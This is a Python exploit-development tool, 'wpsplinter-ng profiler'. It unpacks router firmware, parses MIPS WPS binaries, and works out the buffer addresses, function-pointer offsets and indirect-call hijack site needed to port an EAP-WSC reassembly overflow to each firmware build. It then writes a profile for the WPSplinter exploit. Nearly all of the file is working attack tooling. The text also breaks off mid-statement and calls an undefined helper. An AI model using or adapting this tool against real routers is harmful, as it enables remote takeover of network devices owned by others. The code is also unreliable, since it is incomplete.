#!/usr/bin/env python3
"""
wpsplinter-ng profiler: firmware -> WPS library -> exploit profile

Automates per-firmware porting of the WPSplinter EAP reassembly overflow:

  1. Extract firmware (binwalk3)
  2. Locate WPS binaries (libwps.so / wpsd / wps_monitor)
  3. Parse ELF dynamic symbol table (no section headers needed)
  4. Locate reassembly-buffer candidates via capstone constant-reference
     analysis of the reg_msg_m8sta_* family
  5. Emit a JSON profile consumable by WPSplinter (--profile)

One profile per firmware build covers every router shipping that build.
The crash oracle (wpsplinter --profile ... --mode oracle) verifies the
candidate empirically against the live device.

For authorized research on networks you own or are authorized to test.
"""

import argparse
import hashlib
import json
import os
import shutil
import struct
import subprocess
import sys
import tempfile

try:
    import capstone
    HAS_CAPSTONE = True
except ImportError:
    HAS_CAPSTONE = False

# ELF constants
PT_LOAD, PT_DYNAMIC = 1, 2
DT_NULL, DT_HASH, DT_STRTAB, DT_SYMTAB, DT_STRSZ, DT_SYMENT, DT_GNU_HASH = 0, 4, 5, 6, 10, 11, 0x6ffffef5
EM_MIPS = 8
SHT_DYNSYM = 11

# WPS marker symbols: the EAP reassembly / message-parse family
WPS_MARKERS = (
    "reg_msg_m8sta_parse", "reg_msg_m8sta_new", "reg_msg_m8sta_write",
    "reg_msg_wsc_parse", "state_machine_init_sm", "state_machine_new",
)

# Broadcom SDK EAP-WSC reassembly struct layout (STA struct offsets).
# Held identical across MitraStar GPT-2541GNAC and Netgear DGN2200v4;
# verified per-firmware by the offset scan below.
STRUCT_OFFSETS = {
    "reassembly_buf": 0x814,    # 2048-byte EAP-WSC reassembly buffer
    "declared_len": 0x1014,     # attacker-controlled LF-TLV length
    "total_len": 0x1018,        # running reassembled length
    "rce_a0": 0x1044,           # hijacked: $a0 source for func ptr call
    "rce_func": 0x1048,         # hijacked: indirect-call function pointer
    "rce_tick": 0x104C,         # hijacked: tick-handler function pointer
}
# Offset inside the global wps context holding the STA struct pointer
CTX_STA_SLOT_OFF = 0x2EF4

# Exploit conventions (shared with WPSplinter.py build_overflow_fragments):
FRAG1_HDR = 14          # EAP-WSC header copied into the buffer first
FRAG1_DATA = 1024       # fragment-1 payload size
FRAG2_DATA = 1450       # fragment-2 payload size

# raw MIPS BE instruction encodings used by the word scanners
MIPS_JR_RA = 0x03E00008
MIPS_JALR_T9 = 0x0320F809   # jalr $ra, $t9


# ======================================================================
# ELF parsing (section-header-free: program headers + PT_DYNAMIC only)
# ======================================================================

class ELF:
    def __init__(self, path):
        self.path = path
        with open(path, "rb") as f:
            self.data = f.read()
        if self.data[:4] != b"\x7fELF":
            raise ValueError(f"{path}: not an ELF")
        self.ei_class = self.data[4]        # 1=32, 2=64
        self.ei_data = self.data[5]         # 1=LE, 2=BE
        self.is64 = self.ei_class == 2
        self.little = self.ei_data == 1
        self.end = "<" if self.little else ">"
        self.e_machine = struct.unpack_from(self.end + self._ehdr_fmt(), self.data, 18)[0]

    def _ehdr_fmt(self):
        return "H"  # e_machine at offset 18, halfword regardless of class

    def u16(self, off):
        return struct.unpack_from(self.end + "H", self.data, off)[0]

    def u32(self, off):
        return struct.unpack_from(self.end + "I", self.data, off)[0]

    def u64(self, off):
        return struct.unpack_from(self.end + "Q", self.data, off)[0]

    def addr(self, off):
        return self.u64(off) if self.is64 else self.u32(off)

    def program_headers(self):
        """Yield (p_type, p_offset, p_vaddr, p_filesz, p_memsz)."""
        d = self.data
        if self.is64:
            e_phoff = self.u64(0x20)
            e_phentsize = self.u16(0x36)
            e_phnum = self.u16(0x38)
        else:
            e_phoff = self.u32(0x1C)
            e_phentsize = self.u16(0x2A)
            e_phnum = self.u16(0x2C)
        out = []
        for i in range(e_phnum):
            o = e_phoff + i * e_phentsize
            if self.is64:
                p_type = self.u32(o)
                p_offset = self.u64(o + 0x08)
                p_vaddr = self.u64(o + 0x10)
                p_filesz = self.u64(o + 0x20)
                p_memsz = self.u64(o + 0x28)
            else:
                p_type = self.u32(o)
                p_offset = self.u32(o + 0x04)
                p_vaddr = self.u32(o + 0x08)
                p_filesz = self.u32(o + 0x10)
                p_memsz = self.u32(o + 0x14)
            out.append((p_type, p_offset, p_vaddr, p_filesz, p_memsz))
        return out

    def dynamic_entries(self):
        """Parse PT_DYNAMIC -> list of (tag, value)."""
        ents = []
        for p_type, p_offset, _vaddr, p_filesz, _memsz in self.program_headers():
            if p_type != PT_DYNAMIC:
                continue
            off = p_offset
            end = p_offset + p_filesz
            step = 16 if self.is64 else 8
            while off + step <= min(end, len(self.data)):
                if self.is64:
                    tag, val = self.u64(off), self.u64(off + 8)
                else:
                    tag, val = struct.unpack_from(self.end + "iI", self.data, off)
                if tag == DT_NULL:
                    break
                ents.append((tag, val))
                off += step
        return ents

    def vaddr_to_offset(self, vaddr):
        for p_type, p_offset, p_vaddr, p_filesz, _memsz in self.program_headers():
            if p_type != PT_LOAD:
                continue
            if p_vaddr <= vaddr < p_vaddr + p_filesz:
                return p_offset + (vaddr - p_vaddr)
        return None

    def exported_symbols(self):
        """Walk DT_SYMTAB via DT_HASH/DT_GNU_HASH chain count or strtab scan."""
        ents = dict(self.dynamic_entries())
        if DT_SYMTAB not in ents or DT_STRTAB not in ents:
            return []
        symtab = ents[DT_SYMTAB]
        strtab = ents[DT_STRTAB]
        strsz = ents.get(DT_STRSZ, 0)
        syment = ents.get(DT_SYMENT, 16 if self.is64 else 16)
        count = self._sym_count(ents, symtab, strtab)
        out = []
        for i in range(count):
            so = self.vaddr_to_offset(symtab + i * syment)
            if so is None:
                break
            if self.is64:
                st_name = self.u32(so)
                st_info = self.data[so + 4]
                st_value = self.u64(so + 8)
            else:
                st_name = self.u32(so)
                st_info = self.data[so + 12]
                st_value = self.u32(so + 4)
            if st_name >= strsz and strsz:
                continue
            so_off = self.vaddr_to_offset(strtab + st_name)
            if so_off is None:
                continue
            nul = self.data.find(b"\x00", so_off)
            name = self.data[so_off:nul].decode("ascii", "replace")
            if name:
                out.append((name, st_value, st_info))
        return out

    def _sym_count(self, ents, symtab, strtab):
        """Symbol count via DT_HASH nchain, else gnu-hash last-symbol walk."""
        if DT_HASH in ents:
            hoff = self.vaddr_to_offset(ents[DT_HASH])
            if hoff is not None:
                return self.u32(hoff + 4)  # nchain == symbol count
        if 0x6FFFFEF5 in ents:  # DT_GNU_HASH
            g = self.vaddr_to_offset(ents[0x6FFFFEF5])
            if g is not None:
                if self.is64:
                    return 0
                nbuckets = self.u32(g)
                symoffset = self.u32(g + 4)
                bloom_size = self.u32(g + 8)
                bloom_shift = self.u32(g + 12)
                buckets_off = g + 16 + bloom_size * 4
                buckets = [self.u32(buckets_off + i * 4) for i in range(nbuckets)]
                if not buckets:
                    return symoffset
                last = max(buckets)
                if last < symoffset:
                    return symoffset
                chain_off = buckets_off + nbuckets * 4
                i = last
                while True:
                    v = self.u32(chain_off + (i - symoffset) * 4)
                    i += 1
                    if v & 1:
                        break
                return i
        # Fallback: scan symtab until entries look invalid
        return 512

    def exec_segments(self):
        """Executable PT_LOAD segments (code ranges for constant scanning)."""
        return [(o, v, fs) for (t, o, v, fs, _m) in self.program_headers()
                if t == PT_LOAD and fs > 0]


def sha256_file(path):
    h = hashlib.sha256()
    with open(path, "rb") as f:
        for chunk in iter(lambda: f.read(1 << 16), b""):
            h.update(chunk)
    return h.hexdigest()


# ======================================================================
# capstone-based buffer-candidate discovery
# ======================================================================

def find_buffer_candidates(elf, func_vaddr, func_size=2048):
    """
    Disassemble a function and extract static-address references
    (MIPS: lui %hi / addiu %lo pairs; also raw immediates on other archs).
    Returns sorted list of referenced absolute vaddrs.
    """
    if not HAS_CAPSTONE:
        return []
    file_off = elf.vaddr_to_offset(func_vaddr)
    if file_off is None:
        return []
    if elf.e_machine == EM_MIPS:
        md = capstone.Cs(capstone.CS_ARCH_MIPS,
                         capstone.CS_MODE_MIPS32 + (capstone.CS_MODE_BIG_ENDIAN if not elf.little else 0))
        md.detail = True
    else:
        return []
    code = elf.data[file_off:file_off + func_size]
    refs = []
    hi_reg = {}
    for ins in md.disasm(code, func_vaddr):
        m = ins.mnemonic
        if m == "lui" and len(ins.operands) == 2:
            # lui reg, imm  -> reg = imm << 16
            hi_reg[ins.operands[0].reg] = (ins.operands[1].imm & 0xFFFF) << 16
        elif m in ("addiu", "addi", "ori", "lw", "sw", "sb", "lb", "lbu", "move") and len(ins.operands) >= 2:
            op0, op1 = ins.operands[0], ins.operands[1]
            base = None
            if op1.type == capstone.mips_const.MIPS_OP_MEM:
                base = op1.mem.base
                disp = op1.mem.disp
            elif op1.type == capstone.mips_const.MIPS_OP_IMM:
                base = op0.reg if op0.type == capstone.mips_const.MIPS_OP_REG else None
                disp = op1.imm
            else:
                continue
            if base is not None and base in hi_reg:
                addr = (hi_reg[base] + disp) & 0xFFFFFFFF
                if addr > 0x100000:
                    refs.append(addr)
        if m in ("jr", "j") and ins.address > func_vaddr + 8:
            # heuristic stop: jump-table tail; keep scanning a little
            pass
    return sorted(set(refs))


def analyze_candidate(elf, path):
    """
    Full analysis of one WPS binary.
    Returns dict with fingerprint, symbols, buffer candidates, and the
    static-analysis results (gp, STA chain, vulnerable function, call site).
    """
    info = {
        "path": path,
        "sha256": sha256_file(path),
        "arch": {EM_MIPS: "mips"}.get(elf.e_machine, f"machine_{elf.e_machine}"),
        "endian": "le" if elf.little else "be",
        "bits": 64 if elf.is64 else 32,
        "symbols": {},
        "segments": [],
        "buffer_candidates": [],
        "static_analysis": {},
    }
    for p_type, p_offset, p_vaddr, p_filesz, p_memsz in elf.program_headers():
        if p_type == PT_LOAD and p_memsz > 0:
            info["segments"].append({
                "vaddr": p_vaddr, "filesz": p_filesz, "memsz": p_memsz,
                "writable": None,
            })
    syms = elf.exported_symbols()
    marker_syms = {}
    for name, value, st_info in syms:
        if any(m in name for m in ("m8sta", "reg_msg", "state_machine", "wps")):
            info["symbols"][name] = value
        for marker in WPS_MARKERS:
            if name == marker:
                marker_syms[marker] = value

    # Primary target: reg_msg_m8sta_parse (EAP M8 parser - the vuln class)
    primary = marker_syms.get("reg_msg_m8sta_parse") or marker_syms.get("reg_msg_wsc_parse")
    if primary and HAS_CAPSTONE:
        refs = find_buffer_candidates(elf, primary)
        info["buffer_candidates"] = [
            {"lib_offset": r, "source": f"const-ref@{hex(primary)}"} for r in refs
        ]

    # Static-analysis passes (symbol-free, work on stripped binaries)
    if elf.e_machine == EM_MIPS and not elf.is64:
        try:
            static = static_analysis(elf)
            info["static_analysis"] = static
        except Exception as e:  # keep profile usable even if a pass fails
            info["static_analysis"] = {"error": str(e)}
    return info


# ======================================================================
# static analysis: stripped-binary recovery of the exploit-relevant layout
# ======================================================================

def _iter_exec_words(elf):
    """Yield (vaddr, word) over every PT_LOAD segment (file portion)."""
    for p_type, p_offset, p_vaddr, p_filesz, _memsz in elf.program_headers():
        if p_type != PT_LOAD or p_filesz == 0:
            continue
        for i in range(0, p_filesz - 3, 4):
            w = struct.unpack_from(elf.end + "I", elf.data, p_offset + i)[0]
            yield p_vaddr + i, w


def _sext16(v):
    return v - 0x10000 if v & 0x8000 else v


def derive_gp(elf):
    """
    Recover _gp from the PIC prologue pattern:
        lui   $gp, hi        ; 3C1C____
        addiu $gp, $gp, lo   ; 279C____
        addu  $gp, $gp, $t9  ; 0399E021
    At function entry $t9 == the function address, so gp = (hi<<16) + lo + vaddr.
    Returns (gp, evidence_count) or (None, 0).
    """
    votes = {}
    words = list(_iter_exec_words(elf))
    for i in range(len(words) - 2):
        va, w0 = words[i]
        w1, w2 = words[i + 1][1], words[i + 2][1]
        if w0 & 0xFFFF0000 != 0x3C1C0000:
            continue
        if w1 & 0xFFFF0000 != 0x279C0000:
            continue
        if w2 != 0x0399E021:
            continue
        hi = w0 & 0xFFFF
        lo = _sext16(w1 & 0xFFFF)
        gp = ((hi << 16) + lo + va) & 0xFFFFFFFF
        votes[gp] = votes.get(gp, 0) + 1
    if not votes:
        return None, 0
    gp = max(votes, key=votes.get)
    return gp, votes[gp]


def scan_struct_offsets(elf, extra=(0x1054, 0x1EC4, 0x2EF4)):
    """
    Raw-word scan for lw/sw/addiu touching the SDK struct offsets.
    Returns {name: [{"addr":.., "op":.., "rt":.., "base":..}]}.
    """
    ops = {0x09: "addiu", 0x23: "lw", 0x2B: "sw"}
    want = dict(STRUCT_OFFSETS)
    for off in extra:
        want[f"aux_{off:#x}"] = off
    hits = {k: [] for k in want}
    for va, w in _iter_exec_words(elf):
        op = w >> 26
        mn = ops.get(op)
        if mn is None:
            continue
        off = w & 0xFFFF
        # addiu sign-extends; lw/sw offset is unsigned-encoded but negative
        # offsets appear as their two's complement
        s_off = _sext16(off) if mn == "addiu" else off
        for name, target in want.items():
            if off == (target & 0xFFFF) or s_off == target:
                hits[name].append({
                    "addr": va, "op": mn,
                    "rt": (w >> 16) & 0x1F, "base": (w >> 21) & 0x1F,
                })
    return {k: v for k, v in hits.items() if v}


def find_sta_ptr_store(elf, slot_off=CTX_STA_SLOT_OFF):
    """Find the singleton `sw $r, slot_off($base)` instruction."""
    sites = []
    for va, w in _iter_exec_words(elf):
        if w >> 26 == 0x2B and (w & 0xFFFF) == (slot_off & 0xFFFF):
            sites.append((va, w))
    return sites


def resolve_sta_chain(elf, gp, sw_addr):
    """
    Resolve the STA base from the store site. Two supported shapes:
      A) lw $r, slot($gp); addiu $r, $r, K; sw $r, 0x2ef4($x)   -> STA = P + K
      B) lw $r, slot($gp); sw $r, 0x2ef4($x)                    -> STA = P
    where P = *(gp+slot) resolved from the file initializer (static BSS ctx).
    """
    window = 0x60
    off = elf.vaddr_to_offset(sw_addr)
    if off is None or gp is None:
        return None
    md = capstone.Cs(
        capstone.CS_ARCH_MIPS, capstone.CS_MODE_MIPS32 +
        (capstone.CS_MODE_BIG_ENDIAN if not elf.little else 0))
    md.detail = True
    code = elf.data[max(0, off - window):off + 4]
    base_va = sw_addr - (len(code) & ~3) + 4
    ins_list = list(md.disasm(code, base_va))
    sw_ins = ins_list[-1] if ins_list else None
    if sw_ins is None or len(sw_ins.operands) < 2:
        return None
    stored_reg = sw_ins.operands[0].reg

    slot_disp = None
    addiu_k = 0
    for ins in reversed(ins_list[:-1]):
        if ins.mnemonic == "addiu" and len(ins.operands) == 3:
            dst, src, imm = ins.operands
            if dst.reg == stored_reg and src.type == capstone.mips_const.MIPS_OP_REG:
                addiu_k = imm.imm & 0xFFFFFFFF
                if addiu_k & 0x80000000:
                    addiu_k -= 0x100000000
                stored_reg = src.reg
        elif ins.mnemonic == "lw" and len(ins.operands) == 2:
            dst, mem = ins.operands
            if (dst.reg == stored_reg and
                    mem.type == capstone.mips_const.MIPS_OP_MEM and
                    mem.mem.base == capstone.mips_const.MIPS_REG_GP):
                slot_disp = mem.mem.disp
                break
    if slot_disp is None:
        return None

    ctx_slot = (gp + slot_disp) & 0xFFFFFFFF
    p_off = elf.vaddr_to_offset(ctx_slot)
    if p_off is None:
        return None
    p_val = struct.unpack_from(elf.end + "I", elf.data, p_off)[0]
    if p_val == 0:
        return None
    sta = (p_val + addiu_k) & 0xFFFFFFFF
    return {
        "gp": gp,
        "ctx_ptr_slot": ctx_slot,
        "ctx_ptr_value": p_val,
        "sta_offset_in_ctx": addiu_k,
        "sta_base": sta,
        "store_site": sw_addr,
    }


def find_function_start(elf, addr):
    """Function start heuristic: nearest preceding `jr $ra` + 8 (delay slot)."""
    last_jr = None
    for va, w in _iter_exec_words(elf):
        if va >= addr:
            break
        if w == MIPS_JR_RA:
            last_jr = va
    if last_jr is None:
        return None
    return last_jr + 8


def find_hijack_callsite(elf, max_gap=14):
    """
    Find the indirect hijack: `lw $x, rce_func($y)` followed within max_gap
    instructions by `jalr $25`. Returns (lw_addr, jalr_addr) or (None, None).
    """
    lw_sites = []
    for va, w in _iter_exec_words(elf):
        if w >> 26 == 0x23 and (w & 0xFFFF) == STRUCT_OFFSETS["rce_func"]:
            lw_sites.append(va)
    words = dict(_iter_exec_words(elf))
    for va in lw_sites:
        for j in range(1, max_gap + 1):
            w = words.get(va + 4 * j)
            if w is None:
                break
            if w == MIPS_JALR_T9:
                return va, va + 4 * j
    return None, None


def find_reassembly_fn(elf, buf_sites):
    """
    The vulnerable reassembly function contains the buffer-base accesses
    (addiu/lw/sw with the reassembly_buf offset). Pick the site whose
    enclosing function also reads declared_len/total_len; return its
    function start (snapped forward to the `addiu $sp, $sp, -N` prologue
    when the jr-based start lands on the previous function's padding).
    """
    words = dict(_iter_exec_words(elf))
    for site in buf_sites:
        fs = find_function_start(elf, site)
        if fs is None:
            continue
        for j in range(0, 8):
            va = fs + 4 * j
            w = words.get(va)
            if w is None:
                break
            # addiu $sp, $sp, imm  (opcode 0x09, rs=29, rt=29)
            if w >> 26 == 0x09 and ((w >> 21) & 0x1F) == 29 and ((w >> 16) & 0x1F) == 29:
                return va, site
        return fs, site
    return None, None


def compute_frag2_preserve(sta, buf, ctx_ptr_slot):
    """
    Payload offsets (relative to frag2 data start) the overflow must
    PRESERVE on this firmware: fields the reassembler re-reads after the
    copy. Deriving them from the struct layout:
      frag2 data lands at BUF + (FRAG1_HDR + FRAG1_DATA)
      struct field X sits at BUF + (off - 0x814)
      sta-ptr slot sits at P + 0x2ef4 = STA + 0x1054
    """
    frag2_base = FRAG1_HDR + FRAG1_DATA
    out = []
    for name, off in (("declared_len", STRUCT_OFFSETS["declared_len"]),
                      ("total_len", STRUCT_OFFSETS["total_len"])):
        buf_off = off - STRUCT_OFFSETS["reassembly_buf"]
        idx = buf_off - frag2_base
        if 0 <= idx < FRAG2_DATA:
            out.append({"off": idx, "value": name})
    slot_buf_off = (sta + 0x1054) - buf  # == ctx_ptr_slot - buf
    idx = slot_buf_off - frag2_base
    if 0 <= idx < FRAG2_DATA:
        out.append({"off": idx, "value": "sta_ptr"})
    return out


def derive_ctx_slot_off(elf, gp):
    """
    Derive the global-context layout per firmware, independent of build
    constants. Scans for the session-open store shape:
        lw    $r1, D($gp)      <- context pointer P
        addiu $r2, $r1, K      <- STA = P + K
        sw    $r2, X($r1)      <- *(P + X) = STA
    Candidates are filtered by requiring STA and the reassembly buffer
    (STA + 0x814) to land inside the binary's writable segment (static BSS).
    Returns list of dicts: {"ctx_disp": D, "store_off": X, "sta_k": K,
    "ctx_ptr_value": .., "sta_base": .., "buffer_addr": ..}.
    """
    import capstone
    md = capstone.Cs(
        capstone.CS_ARCH_MIPS, capstone.CS_MODE_MIPS32 +
        (capstone.CS_MODE_BIG_ENDIAN if not elf.little else 0))
    md.detail = True
    MO = capstone.mips_const

    rw = [(v, v + m) for t, _o, v, _f, m in elf.program_headers()
          if t == PT_LOAD and m > 0]

    def in_rw(a):
        return any(lo <= a < hi for lo, hi in rw)

    out = []
    for va, w in _iter_exec_words(elf):
        if w >> 26 != 0x2B:               # sw
            continue
        disp = w & 0xFFFF
        if disp <= 0x800:                 # ctx slot must be deep in the ctx
            continue
        off = elf.vaddr_to_offset(va)
        if off is None:
            continue
        code = elf.data[max(0, off - 0x40):off + 4]
        ins_list = list(md.disasm(code, va - (len(code) & ~3) + 4))
        if not ins_list or ins_list[-1].mnemonic != "sw":
            continue
        sw_ins = ins_list[-1]
        if (len(sw_ins.operands) != 2 or
                sw_ins.operands[1].type != MO.MIPS_OP_MEM):
            continue
        src = sw_ins.operands[0].reg
        base = sw_ins.operands[1].mem.base
        ctx_disp = sta_k = None
        for I in reversed(ins_list[:-1]):
            if len(I.operands) < 2:
                continue
            d0 = I.operands[0]
            if d0.type != MO.MIPS_OP_REG or d0.reg not in (base, src):
                continue
            if I.mnemonic == "lw" and len(I.operands) == 2:
                mem = I.operands[1]
                if (mem.type == MO.MIPS_OP_MEM and
                        mem.mem.base == MO.MIPS_REG_GP):
                    ctx_disp = mem.mem.disp
                    if d0.reg == src and sta_k is None:
                        sta_k = 0
                    break
            if (I.mnemonic in ("addiu", "addi") and len(I.operands) == 3 and
                    I.operands[1].type == MO.MIPS_OP_REG and
                    d0.reg == src):
                imm = I.operands[2].imm
                sta_k = imm - 0x10000 if imm & 0x8000 else imm
                src = I.operands[1].reg
        if ctx_disp is None or sta_k is None or gp is None:
            continue
        # resolve P from the .data initializer at gp+ctx_disp
        p_slot = (gp + ctx_disp) & 0xFFFFFFFF
        p_off = elf.vaddr_to_offset(p_slot)
        if p_off is None:
            continue
        p_val = struct.unpack_from(elf.end + "I", elf.data, p_off)[0]
        if not p_val:
            continue
        sta = (p_val + sta_k) & 0xFFFFFFFF
        buf = (sta + STRUCT_OFFSETS["reassembly_buf"]) & 0xFFFFFFFF
        if not (in_rw(sta) and in_rw(buf)):
            continue
        # score: the real session-open site memsets the struct just before
        # (addiu $6, $zero, SIZE with SIZE >= 0x400)
        score = 1 if sta_k >= 0x400 else 0
        for I in ins_list[:-1]:
            if (I.mnemonic in ("addiu", "addi") and len(I.operands) == 3 and
                    I.operands[1].type == MO.MIPS_OP_REG and
                    I.operands[1].reg == MO.MIPS_REG_ZERO and
                    I.operands[2].imm >= 0x400):
                score += 2
                break
        key = (ctx_disp, disp, sta_k)
        if any(o["ctx_disp"] == ctx_disp and o["store_off"] == disp
               and o["sta_k"] == sta_k for o in out):
            continue
        out.append({"ctx_disp": ctx_disp, "store_off": disp,
                    "sta_k": sta_k, "ctx_ptr_value": p_val,
                    "sta_base": sta, "buffer_addr": buf, "score": score})
    out.sort(key=lambda c: c["score"], reverse=True)
    return out


def _confirm_slot(elf, store_off, buf_sites, max_gap=10):
    """
    Count how many reassembly_buf access sites load their base pointer via
    `lw $r, store_off($s)` within max_gap instructions before the access.
    The true ctx slot feeds the struct-offset code; decoys do not.
    """
    import capstone
    md = capstone.Cs(
        capstone.CS_ARCH_MIPS, capstone.CS_MODE_MIPS32 +
        (capstone.CS_MODE_BIG_ENDIAN if not elf.little else 0))
    md.detail = True
    MO = capstone.mips_const
    hits = 0
    for site in buf_sites:
        off = elf.vaddr_to_offset(site)
        if off is None:
            continue
        code = elf.data[max(0, off - 0x30):off + 4]
        ins_list = list(md.disasm(code, site - (len(code) & ~3) + 4))
        for I in reversed(ins_list[:-1]):
            if (I.mnemonic == "lw" and len(I.operands) == 2 and
                    I.operands[1].type == MO.MIPS_OP_MEM and
                    I.operands[1].mem.disp == store_off):
                hits += 1
                break
    return hits


def static_analysis(elf):
    """Run all passes; returns the static_analysis dict for the profile."""
    result = {}
    gp, votes = derive_gp(elf)
    result["gp"] = gp
    result["gp_evidence"] = votes

    offset_hits = scan_struct_offsets(elf)
    result["struct_offset_hits"] = {
        k: len(v) for k, v in offset_hits.items()
    }
    core = [k for k in STRUCT_OFFSETS if k in offset_hits]
    # honest verification: all offsets present AND the hijack func ptr is
    # actually LOADED somewhere (lw) - stores/addiu alone do not prove the
    # struct layout matches the exploit's assumptions
    func_lw = any(h["op"] == "lw"
                  for h in offset_hits.get("rce_func", []))
    result["layout_verified"] = (sorted(core) == sorted(STRUCT_OFFSETS)
                                 and func_lw)

    # derive the ctx layout per firmware (0x2ef4/0x1ea0 are SDK-typical but
    # other builds relocate the global context - e.g. D-Link 0xfb0/0x780)
    cands = derive_ctx_slot_off(elf, gp)
    result["ctx_layout_candidates"] = [
        {k: (hex(v) if isinstance(v, int) else v) for k, v in c.items()}
        for c in cands]
    # cross-confirm: the true slot is the one the struct-offset code loads
    # (lw $r, store_off($s) shortly before the reassembly_buf accesses)
    buf_sites = [h["addr"] for h in offset_hits.get(
        "reassembly_buf", [])]
    for c in cands:
        c["confirm"] = _confirm_slot(elf, c["store_off"], buf_sites)
    cands.sort(key=lambda c: (c.get("confirm", 0), c.get("score", 0)),
               reverse=True)
    chain = cands[0] if cands else None
    if chain is None:
        # fallback: SDK-typical slot, then the older per-site resolver
        sta_sites = [a for a, _w in find_sta_ptr_store(elf)]
        result["sta_ptr_store_sites"] = sta_sites
        for va in sta_sites:
            chain = resolve_sta_chain(elf, gp, va)
            if chain:
                break
    if chain:
        result.update(chain)
        buf = (chain["sta_base"] + STRUCT_OFFSETS["reassembly_buf"]) & 0xFFFFFFFF
        result["buffer_addr"] = buf
        result["ctx_sta_store_off"] = store_off_of(chain)

        addiu_buf = [h["addr"] for h in offset_hits.get(
            "reassembly_buf", [])]
        fn, site = find_reassembly_fn(elf, addiu_buf)
        result["reassembly_fn"] = fn
        result["buf_addiu_site"] = site
        lw_addr, jalr_addr = find_hijack_callsite(elf)
        result["hijack_lw_site"] = lw_addr
        result["hijack_jalr"] = jalr_addr
        result["frag2_preserve"] = compute_frag2_preserve(
            chain["sta_base"], buf, chain["ctx_ptr_value"] + store_off_of(chain))
    return result


def store_off_of(chain):
    """Store offset from either derivation shape."""
    return chain.get("store_off", CTX_STA_SLOT_OFF)


# ======================================================================
# firmware extraction
# ======================================================================

def extract_firmware(fw_path, workdir, max_depth=4):
    """
    Recursively binwalk-extract the firmware until WPS binaries surface.
    Handles wrapper formats (.img -> zip -> .bin -> jffs2/squashfs) by
    re-extracting the largest nested file when no WPS binary is found.
    Returns the deepest .extracted dir.
    """
    cmd = shutil.which("binwalk3") or shutil.which("binwalk")
    if not cmd:
        raise RuntimeError("binwalk3/binwalk not found")
    target = fw_path
    rootdir = None
    processed = set()
    for depth in range(max_depth):
        r = subprocess.run([cmd, "-e", "-C", workdir, target],
                           capture_output=True, text=True, timeout=600)
        if r.returncode != 0 and not os.listdir(workdir):
            raise RuntimeError(f"binwalk failed: {r.stderr[-400:]}")
        # all extraction dirs anywhere under workdir
        extract_dirs = []
        for root, dirs, _files in os.walk(workdir):
            for d in list(dirs):
                if d.endswith(".extracted"):
                    extract_dirs.append(os.path.join(root, d))
        if not extract_dirs:
            raise RuntimeError("no extraction output found")
        rootdir = max(extract_dirs, key=os.path.getmtime)
        # WPS binaries anywhere in the workdir? -> done
        if find_wps_binaries(workdir):
            return rootdir
        # not yet: unwrap the largest file not already processed
        processed.add(os.path.abspath(target))
        candidates = [p for p in (_largest_files(rootdir)
                                   for _ in [0]) for p in p
                      if os.path.abspath(p) not in processed]
        if not candidates:
            break
        target = candidates[0]
        print(f"    [extract] no WPS binaries yet, unwrapping: "
              f"{os.path.basename(target)}")
    return rootdir


def _largest_files(rootdir, min_size=1 << 20, limit=3):
    """Largest extracted files >1MB, biggest first (unwrap candidates)."""
    files = []
    for root, _dirs, names in os.walk(rootdir):
        for f in names:
            p = os.path.join(root, f)
            try:
                sz = os.path.getsize(p)
            except OSError:
                continue
            if sz >= min_size:
                files.append((sz, p))
    files.sort(reverse=True)
    return [p for _sz, p in files[:limit]]


def find_wps_binaries(rootdir):
    """Find candidate WPS binaries/libs in an extracted rootfs."""
    hits = []
    for root, _dirs, files in os.walk(rootdir):
        for f in files:
            if f in ("libwps.so", "wpsd", "wps_monitor", "libwps.so.0", "libwps.so.1"):
                hits.append(os.path.join(root, f))
    return hits


# ======================================================================
# main
# ======================================================================

def main():
    ap = argparse.ArgumentParser(
        description="wpsplinter-ng profiler: firmware -> exploit profile")
    ap.add_argument("firmware", help="firmware image (.chk, .bin, .trx, ...)")
    ap.add_argument("-o", "--output", default=None,
                    help="profile JSON path (default: profiles/<fw>.json)")
    ap.add_argument("--workdir", default=None, help="extraction workdir")
    args = ap.parse_args()

    fw = os.path.abspath(args.firmware)
    if not os.path.isfile(fw):
        sys.exit(f"[-] firmware not found: {fw}")
    workdir = args.workdir or tempfile.mkdtemp(prefix="wpsp_ng_")
    os.makedirs(workdir, exist_ok=True)

    print(f"[*] Firmware : {fw}")
    print(f"[*] Workdir  : {workdir}")

    print("[*] Extracting (binwalk)...")
    rootdir = extract_firmware(fw, workdir)
    print(f"[+] Extracted: {rootdir}")

    print("[*] Locating WPS binaries...")
    bins = find_wps_binaries(rootdir)
    if not bins:
        sys.exit("[-] No WPS binaries found in firmware")
    for b in bins:
        print(f"    {b}")

    profile = {
        "schema": "wpsplinter-ng-profile/1",
        "firmware": os.path.basename(fw),
        "firmware_sha256": sha256_file(fw),
        "generated": __import__("time").strftime("%Y-%m-%dT%H:%M:%S"),
        "binaries": [],
        "exploit": {
            "buffer_addr": None,      # filled after oracle verification
            "payload_alignment": 4,
            "payload_offset_mod": 2,  # MitraStar: 2 mod 4 (14-byte WSC header)
            "status": "unverified",
        },
        "oracle": {"probes": [], "verified": False},
    }

    for b in bins:
        try:
            elf = ELF(b)
        except ValueError as e:
            print(f"[!] skipping {b}: {e}")
            continue
        if elf.e_machine != EM_MIPS:
            print(f"[!] skipping {b}: not MIPS (machine {elf.e_machine})")
            continue
        print(f"[*] Analyzing {os.path.basename(b)} ({info_arch(elf)})...")
        res = analyze_candidate(elf, b)
        profile["binaries"].append(res)
        print(f"    markers: {len(res['symbols'])} symbols")
        for c in res["buffer_candidates"][:8]:
            print(f"    candidate buffer: lib_offset {c['lib_offset']:#x} ({c['source']})")

        static = res.get("static_analysis") or {}
        if static.get("buffer_addr"):
            sa = static
            print(f"    [static] _gp          : {sa['gp']:#x} ({sa['gp_evidence']} prologues)")
            print(f"    [static] ctx P        : {sa['ctx_ptr_value']:#x} "
                  f"(slot disp {sa.get('ctx_disp', 0):#x}, "
                  f"store off {sa.get('ctx_sta_store_off', 0):#x}, "
                  f"+{sa.get('sta_k', sa.get('sta_offset_in_ctx', 0)):#x})")
            print(f"    [static] STA base     : {sa['sta_base']:#x}")
            print(f"    [static] buffer       : {sa['buffer_addr']:#x} "
                  f"(layout_verified={sa['layout_verified']})")
            if sa.get("reassembly_fn"):
                print(f"    [static] reassembly fn: {sa['reassembly_fn']:#x} "
                      f"(addiu site {sa['buf_addiu_site']:#x})")
            if sa.get("hijack_jalr"):
                print(f"    [static] hijack site  : lw {sa['hijack_lw_site']:#x} "
                      f"-> jalr {sa['hijack_jalr']:#x}")
            pres = sa.get("frag2_preserve") or []
            if pres:
                print("    [static] frag2 preserve: "
